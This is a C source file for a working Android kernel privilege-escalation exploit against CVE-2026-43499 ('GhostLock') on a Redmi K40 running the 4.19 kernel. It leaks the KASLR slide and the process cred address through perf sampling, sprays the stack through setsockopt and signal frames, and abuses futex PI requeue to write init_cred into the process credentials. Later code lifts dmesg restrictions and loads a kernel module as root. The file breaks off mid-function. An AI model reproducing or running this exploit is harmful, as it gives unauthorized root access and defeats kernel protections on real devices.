/*
 * SPDX-License-Identifier: GPL-2.0-only
 *
 * Copyright (C) 2026 某亚瑟
 *
 * This program is free software; you can redistribute it and/or modify it
 * under the terms of the GNU General Public License version 2 as published
 * by the Free Software Foundation.
 *
 * This program is distributed in the hope that it will be useful, but
 * WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the GNU
 * General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License along
 * with this program; if not, see <https://www.gnu.org/licenses/>.
 *
 * Upstream: Repobor/ghostlock-cve-2026-43499-4.19-thyme (GPL-2.0), which
 * derives from ccp-p/...-k40 and IonStack/CVE-2026-43499 (Apache-2.0).
 * See NOTICE for the full component inventory.
 */

/*
 * gl12_alioth.c - GhostLock (CVE-2026-43499) on alioth / 4.19.157-perf-g92c089fc2d37
 *                 (Redmi K40, HyperOS OS1.0.10.0.TKHCNXM, build 2025-10-29)
 * derived from thyme gl12.c; all image/struct offsets recalibrated from this
 * device's own kernel Image
 *          dangling rt_mutex_waiter -> rb_erase_cached() -> 8 byte kernel write
 *
 * Differences to gl10/gl11 (which produced no write at all):
 *
 *  1. stack writer: do_ip_setsockopt copies struct group_source_req (264 B)
 *     into sp+0x20 for optnames 43/44/46/47 (jump table at
 *     0xffffff800a29a8e2).  Measured with build/glp5.c + perf: the copy
 *     destination sits at stack depth 0x370 and covers [0x268,0x370], which
 *     contains the dangling rt_mutex_waiter at depth 0x2f8.  gl10/gl11 used
 *     optname 48, a branch that never copies to the stack, so the waiter was
 *     never reached.
 *
 *  2. trigger: futex_lock_pi() calls __rt_mutex_start_proxy_lock() which
 *     enforces RT_MUTEX_FULL_CHAINWALK, so H_B locking Bf (owned by W)
 *     starts rt_mutex_adjust_prio_chain(W, FULL, Bf, W->pi_blocked_on->lock,
 *     H_B's waiter, H_B).  The chain only requeues (i.e. calls
 *     rt_mutex_dequeue -> rb_erase_cached) when
 *         orig_waiter == task_top_pi_waiter(W)
 *     so W must have no other pi waiter when H_B arrives.  T2's wait on M2 is
 *     the only one, hence T2 uses a timed FUTEX_LOCK_PI and main waits for it
 *     to time out before triggering.  As a second belt main also raises H_B's
 *     scheduling priority (setpriority -10, allowed: RLIMIT_NICE 40) so H_B's
 *     waiter sorts leftmost anyway.
 *
 *  3. tb121 fake rt_mutex: waiter->lock = init_task.pi_waiters (all zero:
 *     wait_lock unlocked, waiters empty, owner NULL) so the chain runs with
 *     owner==NULL, does the erase and returns through the "no owner" path.
 *
 * rb_erase_cached on a node with rb_left==0 and rb_right!=0 executes
 *     __rb_change_child(node, child, parent=pc&~3, root)
 *     child->__rb_parent_color = pc          <-- *(target) = pc
 * so one pass sets  *(main_task->cred) = &init_cred.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <linux/perf_event.h>
#include <net/if.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

/* glibc 的 <sched.h> 只给 SCHED_OTHER；SCHED_NORMAL 是内核叫法，
 * bionic/NDK 里有、宿主机 glibc 没有。补一个等价定义以便在 x86 宿主机上交叉编译。 */
#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

/* ---- all per-build constants live in one place ----
 * target_alioth.h is the single source of truth: every offset there carries
 * its provenance tag and, where applicable, the disassembly that proves it.
 * Keeping them duplicated here is how the upstream fork drifted out of sync
 * with its own documentation; do not reintroduce that. */
#include "target_c1q.h"

int g_soff_base = (int)(STAMP_DEPTH - WAITER_DEPTH);
static int spring_setsockopt(int fd, int lvl, int opt, void *val, unsigned len);   /* A313 */
int g_stamp_shift = 0;   /* ★2296：整体平移涂写内容，不改变窗口 */

#define KIMAGE_TEXT_BASE  0xffffff8008080000ULL

/* Function sizes measured with llvm-nm symbol deltas on this image:
 *   __schedule                     0x1479bb0 .. 0x147a9a8  = 0xdf8
 *   __arm64_sys_sched_setscheduler 0x838a0   .. 0x838d8    = 0x38
 * The upstream constants (0x300 / 0x600 windows, 0xa9c length) are thyme's and
 * were either far too narrow or spilled into the neighbouring function. */
#define LEN_SCHEDULE       0xd48ULL
#define LEN_SCHED_SETSCHED 0x48ULL

/* Waiter field offsets: these are layout facts of struct rt_mutex_waiter,
 * not per-build numbers, so they stay here rather than in target_alioth.h. */


#define W_PC     0x00                 /* tree_entry.__rb_parent_color */
#define W_RIGHT  0x08                 /* tree_entry.rb_right          */
#define W_LEFT   0x10                 /* tree_entry.rb_left           */
#define W_TASK   0x30
#define W_LOCK   0x38
#define W_PRIO   0x40
#define W_DLINE  0x48

#define MCAST_BLOCK_SOURCE 43
#define T2_TIMEOUT_MS      1500
#define CL_TIMEOUT_MS      200

static uint64_t g_text, g_cur;
static uint64_t g_my_cred;
static uint64_t g_ipv_pick; static int g_ipv_ips;   /* ★2447: 本线程 cred 地址 */
static uint64_t g_slab_cur = 0;   /* ★2380: slab 众数，供 run_stage 使用 */
static uint64_t g_pc, g_right, g_lock, g_task;
static uint64_t g_fake_lock, g_zero_val, g_zero_tgt, g_my_cred;
static int g_probe;
static const char *g_ko_path;        /* modes 51/52: module image to stage */
static const char *g_sukisu_script;  /* mode 52: uid 0 setup script to run after the load */
static const char *g_apk_path;       /* mode 52: optional manager APK, installed as uid 0 */
static void *g_ko_buf;               /* modes 51/52: staged image, read before escalation */
static size_t g_ko_len;

/* K plus the cl_* slots are the per-stage dangling-pi_blocked_on cleanup
 * channel (see stage_cleanup).  They live in the stage's own fset so a W left
 * spinning in an earlier stage can never answer a later stage's request. */
struct fset { int L, L2, M1, M2, Bf, K; volatile int cl_req, cl_done, cl_ret; };
static struct fset *g_fs;
static int g_sock;

static volatile int g_h_locked, g_h_unlock;
static unsigned g_ifidx;   /* ★A575: 盖章标定时保留 buf+0x00 的 ifindex */
static volatile int g_t1_go, g_t1_owns_l, g_t1_blocked_m1;
static volatile int g_t2_go, g_t2_owns_m1, g_t2_done, g_t2_ret;
static volatile int g_w_owns_bf, g_w_owns_m2, g_w_queued, g_w_returned, g_w_ret;
static volatile uint64_t g_fx2_bits, g_fx2_cred;
static volatile int g_fx2_go, g_fx2_ok, g_fx2_uid = -12345;
static volatile int g_xmc_ret = -999, g_xmc_mreq = -999, g_xmc_errno;
static volatile int g_fx_phase = 1;   /* ★A366: 1=装 cred，2=NULL 写 fake_cred+4 */
static volatile int g_fx2_go2, g_fx2_ok2;
static volatile int g_pause_go;   /* ★A375: gdb 暂停点（guest 验证用） */
static volatile uint64_t g_fx_bits;
static volatile int g_stamp_go, g_w_stamped, g_stamp_ret, g_stamp_errno, g_stamp_rr;
/* ★A469: CLEAN_PS 喷涂参数取证（main 侧打印，避免覆盖 W 的栈） */
static volatile unsigned long long g_ps_bits, g_ps_waiter, g_ps_lk, g_ps_tgt; static volatile int g_ps_ret;

/* ★A173: rt_sigreturn 512B FP/SIMD 喷涂载体（sigframe.vregs 在 user uc+0x1e0） */
static int g_sig_fill = 0;
static unsigned long g_sig_payload[64];
static void gl_sig(int sig, siginfo_t *si, void *uc_)
{
    unsigned long *v = (unsigned long *)((char *)uc_ + 0x1d8);
    int i;
    (void)sig; (void)si;
    for (i = 0; i < 64; i++)
        v[i] = g_sig_fill ? (0xdead000000000000UL | (unsigned long)(i * 8)) : g_sig_payload[i];
}
/* ★2189b：**setsockopt 之后绝不能再有任何 syscall**。
 * 曾经这里紧跟 printf("[mcast] …") / printf("[stamp] …") / fflush —— 那三次 write()
 * 的栈帧深度覆盖 ~0x140–0x300，正好把刚涂到 waiter(深度0x320) 上的 264 字节洗掉。
 * 这就是「SOFF 怎么扫都不生效、x21 两次都等于同一个 0x17」的真正原因：
 * 0x17 是 write() 留在栈上的确定性残留。
 * 现在只把结果存进全局变量，由 main（另一个线程、另一条栈）事后 mark。 */
static volatile int g_hb_go, g_hb_started, g_hb_ret, g_hb_done;
static volatile int g_tid_w, g_tid_hb, g_tid_t1, g_tid_t2, g_t1_ret, g_t1_done;

static int tid_of(void) { return (int)syscall(SYS_gettid); }

static char state_of(int tid)
{
    char path[64], buf[512], *p;
    FILE *f;
    snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
    f = fopen(path, "r");
    if (!f) return '?';
    if (!fgets(buf, sizeof(buf), f)) { fclose(f); return '?'; }
    fclose(f);
    p = strrchr(buf, ')');
    if (!p) return '?';
    while (*p == ')' || *p == ' ') p++;
    return *p;
}

static void mark(const char *s)
{
    int fd;
    printf("[mark] %s\n", s); fflush(stdout);
    fd = open("/data/local/tmp/gl12.log", O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return;
    write(fd, s, strlen(s));
    write(fd, "\n", 1);
    fsync(fd);
    close(fd);
    if (getenv("G12_MARK_SD")) {   /* ★A386: 崩溃后仍可读（/data/local/tmp 重启即清） */
        int f2 = open("/sdcard/gl_marks.txt", O_WRONLY | O_CREAT | O_APPEND, 0644);
        if (f2 >= 0) { write(f2, s, strlen(s)); write(f2, "\n", 1); fsync(f2); close(f2); }
    }
}

/* ---- modes 51/52: load a module in this process ---------------------- */

/* Stage the image before the exploit writes: it has to be resident when
 * init_module() runs, and after the escalation nothing should depend on
 * reading a file successfully again. */
static int read_file_all(const char *path, void **out, size_t *outlen)
{
    int fd = open(path, O_RDONLY);
    struct stat st;
    void *buf;
    ssize_t n;
    size_t off = 0;

    if (fd < 0) return -1;
    if (fstat(fd, &st) != 0 || st.st_size <= 0) { close(fd); return -1; }
    buf = malloc((size_t)st.st_size);
    if (!buf) { close(fd); return -1; }
    while (off < (size_t)st.st_size) {
        n = read(fd, (char *)buf + off, (size_t)st.st_size - off);
        if (n <= 0) { free(buf); close(fd); return -1; }
        off += (size_t)n;
    }
    close(fd);
    *out = buf;
    *outlen = (size_t)st.st_size;
    return 0;
}

/* A module that wedges the kernel reboots before anything can be read back, so
 * the only surviving evidence is ramoops.  /sys/fs/pstore is dr-xr-x--- log and
 * its files are root-only, which uid 0 without a capability cannot open; after
 * r2 we hold init_cred, so there is CAP_DAC_OVERRIDE and this can run before
 * init_module().  fsync the copies so the next mount replays them. */
static void dump_pstore(const char *outdir)
{
    DIR *d = opendir("/sys/fs/pstore");
    struct dirent *de;
    int n = 0;

    if (!d) { mark("pstore-none"); return; }
    mkdir(outdir, 0777);
    while ((de = readdir(d)) != NULL) {
        char path[128], out[128], buf[8192], b[160];
        size_t total = 0;
        ssize_t r;
        int fd, ofd;

        if (de->d_name[0] == '.') continue;
        snprintf(path, sizeof(path), "/sys/fs/pstore/%s", de->d_name);
        snprintf(out, sizeof(out), "%s/%s", outdir, de->d_name);
        fd = open(path, O_RDONLY);
        if (fd < 0) {
            snprintf(b, sizeof(b), "pstore-open-ep: %s (%s)", de->d_name, strerror(errno));
            mark(b);
            continue;
        }
        ofd = open(out, O_WRONLY | O_CREAT | O_TRUNC, 0666);
        if (ofd < 0) { close(fd); continue; }
        while ((r = read(fd, buf, sizeof(buf))) > 0) {
            if (write(ofd, buf, (size_t)r) != r) break;
            total += (size_t)r;
        }
        fsync(ofd);
        close(ofd);
        close(fd);
        n++;
        snprintf(b, sizeof(b), "pstore: %s %zu bytes", de->d_name, total);
        mark(b);
    }
    closedir(d);
    {
        char b[64];
        snprintf(b, sizeof(b), "pstore-done files=%d", n);
        mark(b);
    }
}

/* Two legs under one credential: dmesg_restrict (root:root 0644) is writable by
 * uid 0 here - we hold init_cred - and the ring buffer needs no capability once
 * the sysctl is 0.  syslog(2) is not hooked by the module, so this still works
 * when its syscall hooks have wedged execve/stat. */
#define SYSLOG_ACTION_READ_ALL 3
#define SYSLOG_ACTION_SIZE_BUFFER 10
#ifndef __NR_syslog
#define __NR_syslog 116
#endif

static void dmesg_unrestrict(void)
{
    int fd = open("/proc/sys/kernel/dmesg_restrict", O_WRONLY);

    if (fd < 0) { mark("dmesg-unrestrict-open-ep"); return; }
    if (write(fd, "0", 1) == 1) mark("dmesg-unrestrict-ok");
    else mark("dmesg-unrestrict-write-ep");
    close(fd);
}

/* Dump the ring buffer to `path` (fsynced) and echo the module/SELinux lines to
 * stdout, which lands in gl12.out.  Called right after init_module() returns:
 * every init message, every avc denial and every failed patch is in the window. */
static void klog_save(const char *path, const char *tag)
{
    static char *buf;
    static size_t cap;
    char b[192];
    long n;

    if (!buf) {
        long sz = syscall(__NR_syslog, SYSLOG_ACTION_SIZE_BUFFER, NULL, 0);
        if (sz < 0 || sz > (8 << 20)) sz = (1 << 20);
        cap = (size_t)sz + (64 << 10);
        buf = malloc(cap);
        if (!buf) { mark("klog-nomem"); return; }
    }
    n = syscall(__NR_syslog, SYSLOG_ACTION_READ_ALL, buf, (long)cap - 1);
    if (n <= 0) {
        snprintf(b, sizeof(b), "klog-%s-read-ep eno=%d", tag, errno);
        mark(b);
        return;
    }
    buf[n] = '\0';
    {
        int ofd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0666);
        if (ofd < 0) {
            mark("klog-save-open-ep");
        } else {
            ssize_t w = write(ofd, buf, (size_t)n);
            fsync(ofd);
            close(ofd);
            snprintf(b, sizeof(b), "klog-%s %ld bytes (wrote %zd)", tag, n, w);
            mark(b);
        }
    }
    {
        /* strtok destroys buf, so this runs after the file is on disk */
        char *p = strtok(buf, "\n");
        int hits = 0;

        printf("=== klog %s (filtered) ===\n", tag);
        for (; p; p = strtok(NULL, "\n")) {
            if (!strstr(p, "KernelSU") && !strstr(p, "ksu") && !strstr(p, "syscall") &&
                !strstr(p, "avc:") && !strstr(p, "selinux") && !strstr(p, "SELinux") &&
                !strstr(p, "WARNING:") && !strstr(p, "BUG:") &&
                !strstr(p, "Unable to handle") && !strstr(p, "Call trace"))
                continue;
            printf("%s\n", p);
            if (++hits >= 400) { printf("... (truncated)\n"); break; }
        }
        printf("=== klog %s end hits=%d ===\n", tag, hits);
        fflush(stdout);
    }
}

static void ms(int n)
{
    struct timespec ts;
    ts.tv_sec = n / 1000;
    ts.tv_nsec = (long)(n % 1000) * 1000000L;
    nanosleep(&ts, NULL);
}

static void waitv(volatile int *p) { while (!*p) sched_yield(); }

static int waitms(volatile int *p, int lim)
{
    for (int i = 0; i < lim; i++) { if (*p) return 1; ms(1); }
    return *p ? 1 : 0;
}

static volatile unsigned *g_ev;   /* ★A686: 前向声明（fut/盖章处要用它存 SP）*/
static uint64_t g_cand[8]; static int g_candn;   /* ★A697: x8 候选（按票数降序）*/
static uint64_t g_slide; static int g_slide_ok;   /* ★A701: KASLR slide */
static int fut(int *u, int op, int val, void *to, int *u2, int v3)
{
    long r;
    /* ★A687: 把本函数入口的 SP 压下去 G12_FUT_PAD 字节，令 futex 与盖章两次
     * syscall 的入口 SP 对齐（实测差 0x6E0）⇒ waiter 才会恰好落在 buf+0x80。*/
    { size_t _pad = getenv("G12_FUT_PAD") ? strtoul(getenv("G12_FUT_PAD"), NULL, 0) : 0;
      if (_pad) { volatile char *_pp2 = (volatile char *)__builtin_alloca(_pad); _pp2[0] = 0; } }
    errno = 0;
    { uint64_t _sf; __asm__ __volatile__("mov %0, sp" : "=r"(_sf));
      if (g_ev && (op & 0x7f) == 11) {   /* ★A686b: 只采 W 线程创建 waiter 的 FUTEX_WAIT_REQUEUE_PI */
          g_ev[8] = (unsigned)_sf; g_ev[9] = (unsigned)(_sf >> 32);
          g_ev[12] = (unsigned)op; __sync_synchronize(); } }
    r = syscall(SYS_futex, u, op, val, to, u2, v3);
    return (r < 0) ? -errno : (int)r;
}

static int lock_pi(int *u)
{
    return fut(u, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
}

static int lock_pi_to(int *u, long ms_to)
{
    struct timespec ts;
    /* FUTEX_LOCK_PI takes an *absolute CLOCK_REALTIME* deadline (do_futex only
     * converts relative time for FUTEX_WAIT), so build it from CLOCK_REALTIME. */
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += ms_to / 1000;
    ts.tv_nsec += (ms_to % 1000) * 1000000L;
    if (ts.tv_nsec >= 1000000000L) { ts.tv_sec++; ts.tv_nsec -= 1000000000L; }
    return fut(u, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, &ts, NULL, 0);
}

static int unlock_pi(int *u)
{
    return fut(u, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
}

static int cmp_requeue_pi(int *u, int *u2)
{
    return fut(u, FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 1,
               (void *)(uintptr_t)1, u2, 0);
}

/* ------- dropping the dangling pi_blocked_on (per stage) ------------------
 *
 * The requeue dance leaves W->pi_blocked_on pointing at W's own stack frame
 * after W returned: rt_mutex_adjust_prio_chain() dequeues the waiter but does
 * not clear task->pi_blocked_on, and the other two clear sites are the ones
 * this state never reaches - try_to_take_rt_mutex() (only when the task takes
 * a lock) and remove_waiter() (the give-up path).  That stale pointer is what
 * made a second exploit run in the same boot unsafe: it points into a vmap
 * stack that is unmapped once the stage's threads die, and any later chain
 * walk over it follows it as waiter->lock.
 *
 * remove_waiter() runs on every give-up exit of a PI futex wait, which
 * futex_lock_pi reaches on timeout.  So the W thread itself drops the stale
 * pointer by blocking on a PI futex main owns and timing out.
 * pi_blocked_on is per task, which is why W and not main must run the wait. */

/* W side: block on this stage's K word until the timeout fires. */
static void dangle_drop(struct fset *fs)
{
    int req = fs->cl_req;

    fs->cl_ret = lock_pi_to(&fs->K, CL_TIMEOUT_MS);
    __sync_synchronize();
    fs->cl_done = req;
    __sync_synchronize();
}

/* main side: take K, ask the stage's W for the timeout, wait for the ack.
 * Returns 0 only when W reported -ETIMEDOUT, i.e. the remove_waiter() exit. */
static int stage_cleanup(struct fset *fs)
{
    int req, i, r;
    char b[48];

    /* before W returned from the requeue wait there is no stale pointer, and
     * a W still parked inside the wait cleans up in the kernel on its own */
    if (!g_w_returned) return 0;
    r = lock_pi(&fs->K);
    if (r) { mark("cal-hold-ep"); return 1; }
    req = fs->cl_done + 1;
    __sync_synchronize();
    fs->cl_req = req;
    __sync_synchronize();
    for (i = 0; i < 3000 && fs->cl_done != req; i++) ms(1);
    unlock_pi(&fs->K);
    if (fs->cl_done != req) { mark("cal-noack"); return 2; }
    snprintf(b, sizeof(b), "cal-ret=%d", fs->cl_ret);
    mark(b);
    return (fs->cl_ret == -ETIMEDOUT) ? 0 : 3;
}

/* ---------------- perf: KASLR slide + current ------------------------ */

struct prec { uint64_t ip, sp, x0, x8, x10, x19, x20, x21, x25, x27; };

static int perf_open(int pid)
{
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    if (getenv("G12_LEAK_CRED")) {         /* ★2456: CPU_CLOCK period=1 + 64MB 缓冲 */
        pe.type = PERF_TYPE_SOFTWARE;
        pe.config = PERF_COUNT_SW_CPU_CLOCK;
        pe.sample_period = 1;
    } else {
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CPU_CLOCK;
    pe.sample_period = 60;
    }
    pe.size = sizeof(pe);
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 33) - 1;
    pe.wakeup_events = 64;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    return (int)syscall(__NR_perf_event_open, &pe, pid, -1, -1, 0);
}

/* One sample per context switch of this thread: the recorded IP is inside
 * __schedule, where current lives in x25 (mrs sp_el0) / x20 (rq->curr). */
static int perf_open_cs(int pid)
{
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CONTEXT_SWITCHES;
    pe.sample_period = 1;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 33) - 1;
    pe.wakeup_events = 8;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    return (int)syscall(__NR_perf_event_open, &pe, pid, -1, -1, 0);
}

/* record samples of `it` iterations of sched_yield() with the cs event */
static int collect_cs(struct prec *out, int max, long it)
{
    int fd = perf_open_cs(0);
    size_t data_sz = 1 << 20;
    void *base;
    int n = 0;

    if (fd < 0) { printf("[!] perf cs open errno=%d\n", errno); return 0; }
    base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf cs mmap errno=%d\n", errno); close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (long i = 0; i < it; i++) syscall(SYS_sched_yield);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        uint64_t head = meta->data_head, tail = meta->data_tail;
        __sync_synchronize();
        while (tail < head && n < max) {
            struct perf_event_header hdr;
            size_t off = tail % data_sz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                uint64_t regs[33];
                memcpy(&out[n].ip, p, 8);
                p += 16;
                memcpy(regs, p, sizeof(regs));
                out[n].sp = regs[31];
                out[n].x0 = regs[0];
                out[n].x8 = regs[8];
                out[n].x10 = regs[10];
                out[n].x19 = regs[19];
                out[n].x20 = regs[20];
                out[n].x21 = regs[21];
                out[n].x25 = regs[25];
                out[n].x27 = regs[27];
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
    munmap(base, data_sz + 4096);
    close(fd);
    return n;
}

static int collect(struct prec *out, int max, int mode);   /* fwd for leak_cred_x8 */
/* ★A569 前置声明：getuid 自旋线程 + 定向采样 */
static volatile int g_gu_stop, g_gu_tid;
static void *gu_thread(void *a);
static int collect_tid(pid_t tid, struct prec *out, int max, int dur_ms);
/* ★A701 KASLR slide 泄漏：perf 采样的 ip 是运行期内核地址，
 *  正确 slide S 满足：对每个样本 (ip - g_text - S) 落在内核 text 段 [0,0x2695260]。
 *  arm64 KASLR 以 2MB 对齐 ⇒ 对每个样本枚举 20 个候选 S 打histogram，正确那个会被每个样本 +1。*/
static uint64_t leak_kaslr_slide(void)
{
    /* ★A702: 用 collect(mode 0) 取内核 ip，并按 el0_svc 热锚点反解 2MB 对齐的 slide
     *   （与仓库里已有的 leak_slide() 同法，但不覆盖 g_text）。*/
    static const uint64_t hot[] = { 0x1a980ULL, 0x1a900ULL, 0x44c0ULL, 0x1a9c8ULL, 0x1a904ULL };
    enum { N4 = 40000 };
    struct prec *rs4 = calloc(N4, sizeof(*rs4));
    static uint64_t cand[256]; static int cnt2[256];
    int nc = 0, best = 0, i, k, h, n4, nhot = 5;
    uint64_t bs = 0;
    if (!rs4) return 0;
    for (k = 0; k < 256; k++) cnt2[k] = 0;
    n4 = collect(rs4, N4, 0);
    for (i = 0; i < n4; i++) {
        for (h = 0; h < nhot; h++) {
            uint64_t c = (rs4[i].ip - KIMAGE_TEXT_BASE - hot[h]) & ~0x1fffffULL;
            if (c > 0x40000000ULL) continue;
            for (k = 0; k < nc; k++) if (cand[k] == c) break;
            if (k == nc) { if (nc >= 256) continue; cand[nc] = c; cnt2[nc] = 0; nc++; }
            if (++cnt2[k] > best) { best = cnt2[k]; bs = c; }
        } }
    free(rs4);
    { char _sm2[176]; snprintf(_sm2, sizeof _sm2, "kaslr n=%d score=%d slide=%llx base=%llx",
          n4, best, (unsigned long long)bs, (unsigned long long)(KIMAGE_TEXT_BASE + bs)); mark(_sm2); }
    if (best < 8) { g_slide_ok = 0; return 0; }
    g_slide_ok = 1; g_slide = bs;
    return bs;
}

static uint64_t leak_cred_x8(void)   /* ★A406: 从 getuid 路径的 x8 采样里捞 real cred 地址 */
{
    enum { N = 120000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64]; int cnt[64]; int nv = 0, i, k, n, best = 0;
    uint64_t bv = 0;
    if (!rs) return 0;
    /* ★A699: 采样窗口内必须有"我们在自旋 getuid"，否则 x8 采到的是别的任务的 cred。
     * 之前 G12_GU_SAMPLE 只在另一个泄漏函数里用（且走 per-tid 采样、本机被拒），
     * 这里直接起 4 个自旋线程把我们的 getuid 打进采样热点。*/
    { pthread_t _gt[4]; int _gi, _ng = 0;
      g_gu_stop = 0;
      for (_gi = 0; _gi < 4; _gi++) if (pthread_create(&_gt[_ng], 0, gu_thread, 0) == 0) _ng++;
      usleep(60000);
      n = collect(rs, N, 7);
      g_gu_stop = 1;
      for (_gi = 0; _gi < _ng; _gi++) pthread_join(_gt[_gi], 0); }
    /* ★A700: 精确过滤 —— 只认 IP 落在 __arm64_sys_getuid(g_text+0x54bfc..+0x54c24) 内的样本，
     * 那里的 x8 必然是 current_cred()（我们 4 个自旋线程会让这类样本很多）。*/
    { int _gn = 0, _g2; uint64_t _gv[16]; int _gc[16];
      for (i = 0; i < n; i++) {
          uint64_t _off = rs[i].ip - g_text;
          if (_off < 0x54bfcULL || _off >= 0x54c24ULL) continue;
          uint64_t v = rs[i].x8;
          if ((v >> 32) != 0xffffffc0ULL && (v >> 32) != 0xffffffc1ULL &&
              (v >> 32) != 0xffffffc2ULL && (v >> 32) != 0xffffffc3ULL) continue;
          if (v & 7) continue;
          for (_g2 = 0; _g2 < _gn; _g2++) if (_gv[_g2] == v) break;
          if (_g2 == _gn) { if (_gn >= 16) continue; _gv[_gn] = v; _gc[_gn] = 0; _gn++; }
          _gc[_g2]++; }
      { int _bi = -1, _j2; for (_j2 = 0; _j2 < _gn; _j2++) if (_bi < 0 || _gc[_j2] > _gc[_bi]) _bi = _j2;
        { char _gm[160]; int _tot = 0; for (_j2 = 0; _j2 < _gn; _j2++) _tot += _gc[_j2];
          snprintf(_gm, sizeof _gm, "gu-ip n=%d ipcand=%d", _tot, _gn); mark(_gm); }
        if (_bi >= 0 && _gc[_bi] >= 20) {
            g_my_cred = _gv[_bi];
            { char _gm2[160]; snprintf(_gm2, sizeof _gm2, "gu-cred %llx votes=%d/%d",
                (unsigned long long)_gv[_bi], _gc[_bi], (_gn>0?_gc[_bi]:0)); mark(_gm2); }
        } } }
    for (i = 0; i < n; i++) {
        uint64_t v = rs[i].x8;
        if ((v >> 40) != 0xffffffULL) continue;
        if ((v >> 32) == 0xffffff80ULL) continue;
        if (v & 0x3f) continue;              /* ★A408: cred 是 kmalloc 对象，64 对齐 */
        if ((v & 0xfff) == 0) continue;      /* ★A408: 排除页对齐（perf buffer / slab page / vmemmap） */
        if (v < 0xffffffc000000000ULL || v > 0xffffffc300000000ULL) continue;   /* physmap 区间 */
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        if (++cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    /* ★A697: 把候选按票数降序存进 g_cand，供 G12_CRED_IDX 逐个尝试 */
    { int _a, _b2; g_candn = 0;
      for (_a = 0; _a < nv && g_candn < 8; _a++) {
          int _bi = -1, _j, _skip, _k2;
          for (_j = 0; _j < nv; _j++) { _skip = 0;
              for (_k2 = 0; _k2 < g_candn; _k2++) if (g_cand[_k2] == vals[_j]) _skip = 1;
              if (_skip || cnt[_j] <= 0) continue;
              if (_bi < 0 || cnt[_j] > cnt[_bi]) _bi = _j; }
          if (_bi < 0) break;
          g_cand[g_candn++] = vals[_bi];
          (void)_b2;
      } }
    { int f = open("/sdcard/gl_x8.txt", O_WRONLY | O_CREAT | O_TRUNC, 0644);
      if (f >= 0) { char b[256]; int l = snprintf(b, sizeof b, "n=%d nv=%d best=%#llx votes=%d\n", n, nv,
                                                   (unsigned long long)bv, best);
          int q; for (q = 0; q < 3 && q < nv; q++) {
              int bi = -1, j; for (j = 0; j < nv; j++) if (cnt[j] > 0) { bi = j; break; }
              if (bi < 0) break;
              l += snprintf(b + l, sizeof b - l, "  cand%#llx x%d\n", (unsigned long long)vals[bi], cnt[bi]);
              cnt[bi] = 0; }
          write(f, b, (size_t)l); fsync(f); close(f); } }
    free(rs);
    printf("[x8] n=%d nv=%d cred=%#llx votes=%d\n", n, nv, (unsigned long long)bv, best);
    fflush(stdout);
    { /* ★A696: 把候选分布打进 marks，判断泄漏到的 cred 到底可不可信 */
      char _xm[224]; int _l2 = snprintf(_xm, sizeof _xm, "x8stat n=%d nv=%d best=%llx votes=%d",
          n, nv, (unsigned long long)bv, best);
      int _q, _used[3] = {-1,-1,-1};
      for (_q = 0; _q < 3 && _q < nv; _q++) {
          int _bi = -1, _j, _k, _skip;
          for (_j = 0; _j < nv; _j++) { _skip = 0;
              for (_k = 0; _k < _q; _k++) if (_used[_k] == _j) _skip = 1;
              if (_skip || cnt[_j] <= 0) continue;
              if (_bi < 0 || cnt[_j] > cnt[_bi]) _bi = _j; }
          if (_bi < 0) break;
          _used[_q] = _bi;
          if (_l2 < (int)sizeof _xm - 32)
              _l2 += snprintf(_xm + _l2, sizeof _xm - _l2, " c%d=%llx/%d", _q,
                              (unsigned long long)vals[_bi], cnt[_bi]); }
      mark(_xm); }
    if (bv) g_my_cred = bv;
    { const char *_ci = getenv("G12_CRED_IDX");
      if (_ci && _ci[0]) { int _ix = atoi(_ci);
          char _cm2[128];
